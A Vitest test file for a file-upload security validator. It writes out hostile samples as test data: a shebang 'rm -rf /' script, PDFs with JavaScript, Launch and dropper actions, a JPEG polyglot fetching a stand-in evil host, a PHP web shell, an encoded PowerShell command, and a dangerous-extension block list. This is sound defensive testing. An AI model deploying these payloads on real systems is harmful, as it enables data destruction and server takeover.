import { describe, expect, it } from 'vitest';
import { validateUploadedFileSecurity } from '../../src/intelligence/fileSecurity';

const enc = new TextEncoder();

function concatBytes(...parts: Uint8Array[]): Uint8Array {
  const total = parts.reduce((acc, p) => acc + p.length, 0);
  const out = new Uint8Array(total);
  let offset = 0;
  for (const p of parts) {
    out.set(p, offset);
    offset += p.length;
  }
  return out;
}

const VALID_PDF_BYTES = enc.encode(
  '%PDF-1.7\n1 0 obj\n<< /Type /Catalog /Pages 2 0 R /OpenAction [3 0 R /Fit] >>\nendobj\n%%EOF\n'
);
const VALID_PNG_BYTES = new Uint8Array([
  0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0x00, 0x00, 0x00, 0x0d,
]);
const VALID_JPEG_BYTES = new Uint8Array([
  0xff, 0xd8, 0xff, 0xe0, 0x00, 0x10, 0x4a, 0x46, 0x49, 0x46, 0x00, 0x01,
]);
const VALID_WEBP_BYTES = concatBytes(
  enc.encode('RIFF'),
  new Uint8Array([0x24, 0x00, 0x00, 0x00]),
  enc.encode('WEBP'),
  new Uint8Array([0x56, 0x50, 0x38, 0x20])
);

describe('Uploaded file security validator', () => {
  it('accepts clean PDF (including harmless /OpenAction /Fit), JPEG, PNG, WEBP and plain TXT', () => {
    expect(
      validateUploadedFileSecurity({
        filename: 'police-assurance.pdf',
        mimeType: 'application/pdf',
        bytes: VALID_PDF_BYTES,
      })
    ).toEqual({
      safe: true,
      detectedKind: 'pdf',
      canonicalMimeType: 'application/pdf',
    });

    expect(
      validateUploadedFileSecurity({
        filename: 'permis.png',
        mimeType: 'image/png',
        bytes: VALID_PNG_BYTES,
      })
    ).toEqual({
      safe: true,
      detectedKind: 'png',
      canonicalMimeType: 'image/png',
    });

    expect(
      validateUploadedFileSecurity({
        filename: 'photo.jpg',
        mimeType: 'image/jpeg',
        bytes: VALID_JPEG_BYTES,
      })
    ).toEqual({
      safe: true,
      detectedKind: 'jpeg',
      canonicalMimeType: 'image/jpeg',
    });

    expect(
      validateUploadedFileSecurity({
        filename: 'scan.webp',
        mimeType: 'image/webp',
        bytes: VALID_WEBP_BYTES,
      })
    ).toEqual({
      safe: true,
      detectedKind: 'webp',
      canonicalMimeType: 'image/webp',
    });

    expect(
      validateUploadedFileSecurity({
        filename: 'notes-entretien.txt',
        mimeType: 'text/plain',
        bytes: enc.encode('Service 60000 km - vidange huile 5W30 - CHF 320.00'),
      })
    ).toEqual({
      safe: true,
      detectedKind: 'text',
      canonicalMimeType: 'text/plain',
    });
  });

  it('rejects dangerous script, web, macro and executable extensions (including double extensions)', () => {
    const blockedNames = [
      'payload.html',
      'icon.svg',
      'run.js',
      'install.exe',
      'script.ps1',
      'launch.bat',
      'shell.sh',
      'webshell.php',
      'macro.docm',
      'contrat.pdf.exe',
      'evil.js.pdf',
      'fake.svg.png',
    ];
    for (const filename of blockedNames) {
      const res = validateUploadedFileSecurity({
        filename,
        mimeType: 'application/octet-stream',
        bytes: VALID_PDF_BYTES,
      });
      expect(res.safe, `Expected ${filename} to be blocked`).toBe(false);
      if (!res.safe) {
        expect(res.reasonCode).toBe('dangerous_extension');
      }
    }
  });

  it('rejects executable binary signatures even when renamed to .pdf or .jpg', () => {
    const peBytes = concatBytes(
      enc.encode('MZ'),
      new Uint8Array([0x90, 0x00, 0x03, 0x00]),
      enc.encode('This program cannot be run in DOS mode\0\0PE\0\0')
    );
    const elfBytes = new Uint8Array([0x7f, 0x45, 0x4c, 0x46, 0x02, 0x01, 0x01]);
    const zipBytes = new Uint8Array([0x50, 0x4b, 0x03, 0x04, 0x14, 0x00]);
    const shebangBytes = enc.encode('#!/bin/sh\nrm -rf /\n');

    for (const bytes of [peBytes, elfBytes, zipBytes, shebangBytes]) {
      const res = validateUploadedFileSecurity({
        filename: 'contrat.pdf',
        mimeType: 'application/pdf',
        bytes,
      });
      expect(res.safe).toBe(false);
      if (!res.safe) {
        expect(res.reasonCode).toBe('executable_binary');
      }
    }
  });

  it('rejects HTML or SVG content disguised with a .pdf or .png extension', () => {
    const htmlAsPdf = validateUploadedFileSecurity({
      filename: 'police.pdf',
      mimeType: 'application/pdf',
      bytes: enc.encode('<!DOCTYPE html><html><script>alert(1)</script></html>'),
    });
    expect(htmlAsPdf.safe).toBe(false);
    if (!htmlAsPdf.safe) {
      expect(htmlAsPdf.reasonCode).toBe('magic_mismatch');
    }

    const svgAsPng = validateUploadedFileSecurity({
      filename: 'vehicule.png',
      mimeType: 'image/png',
      bytes: enc.encode('<svg onload="alert(1)"></svg>'),
    });
    expect(svgAsPng.safe).toBe(false);
    if (!svgAsPng.safe) {
      expect(svgAsPng.reasonCode).toBe('magic_mismatch');
    }
  });

  it('rejects PDFs containing /JavaScript, /JS, hex-obfuscated names, /Launch, /XFA, javascript: URI or dangerous embedded files', () => {
    const maliciousPdfs = [
      '%PDF-1.7\n1 0 obj << /Type /Action /S /JavaScript /JS (app.alert(1)) >> endobj\n',
      '%PDF-1.7\n1 0 obj << /S /J#61vaScript /#4a#53 (app.alert(1)) >> endobj\n',
      '%PDF-1.7\n1 0 obj << /Type /Action /S /Launch /F (cmd.exe) >> endobj\n',
      '%PDF-1.7\n1 0 obj << /AcroForm << /XFA 5 0 R >> >> endobj\n',
      '%PDF-1.7\n1 0 obj << /A << /S /URI /URI (javascript:alert(1)) >> >> endobj\n',
      '%PDF-1.7\n1 0 obj << /EF << /F 4 0 R >> /Type /Filespec /UF (dropper.exe) /Subtype /EmbeddedFile >> endobj\n',
    ];

    for (const src of maliciousPdfs) {
      const res = validateUploadedFileSecurity({
        filename: 'contrat-piege.pdf',
        mimeType: 'application/pdf',
        bytes: enc.encode(src),
      });
      expect(res.safe, `Expected malicious PDF to be blocked: ${src}`).toBe(
        false
      );
      if (!res.safe) {
        expect(res.reasonCode).toBe('pdf_active_script');
      }
    }
  });

  it('rejects JPEG/PNG polyglots containing embedded script or PHP payloads', () => {
    const jpegWithScript = concatBytes(
      VALID_JPEG_BYTES,
      enc.encode('<script>fetch("https://evil.invalid")</script>')
    );
    const res1 = validateUploadedFileSecurity({
      filename: 'photo.jpg',
      mimeType: 'image/jpeg',
      bytes: jpegWithScript,
    });
    expect(res1.safe).toBe(false);
    if (!res1.safe) {
      expect(res1.reasonCode).toBe('embedded_script');
    }

    const pngWithPhp = concatBytes(
      VALID_PNG_BYTES,
      enc.encode('<?php system($_GET["x"]); ?>')
    );
    const res2 = validateUploadedFileSecurity({
      filename: 'scan.png',
      mimeType: 'image/png',
      bytes: pngWithPhp,
    });
    expect(res2.safe).toBe(false);
    if (!res2.safe) {
      expect(res2.reasonCode).toBe('embedded_script');
    }
  });

  it('rejects plain text files containing executable script payloads and rejects empty/oversized files', () => {
    const txtScript = validateUploadedFileSecurity({
      filename: 'notes.txt',
      mimeType: 'text/plain',
      bytes: enc.encode('powershell.exe -EncodedCommand ZQBjAGgAbwA='),
    });
    expect(txtScript.safe).toBe(false);

    const empty = validateUploadedFileSecurity({
      filename: 'vide.pdf',
      mimeType: 'application/pdf',
      bytes: new Uint8Array(0),
    });
    expect(empty.safe).toBe(false);
    if (!empty.safe) expect(empty.reasonCode).toBe('empty_file');

    const tooBig = validateUploadedFileSecurity({
      filename: 'huge.pdf',
      mimeType: 'application/pdf',
      bytes: VALID_PDF_BYTES,
      maxBytes: 10,
    });
    expect(tooBig.safe).toBe(false);
    if (!tooBig.safe) expect(tooBig.reasonCode).toBe('file_too_large');
  });
});
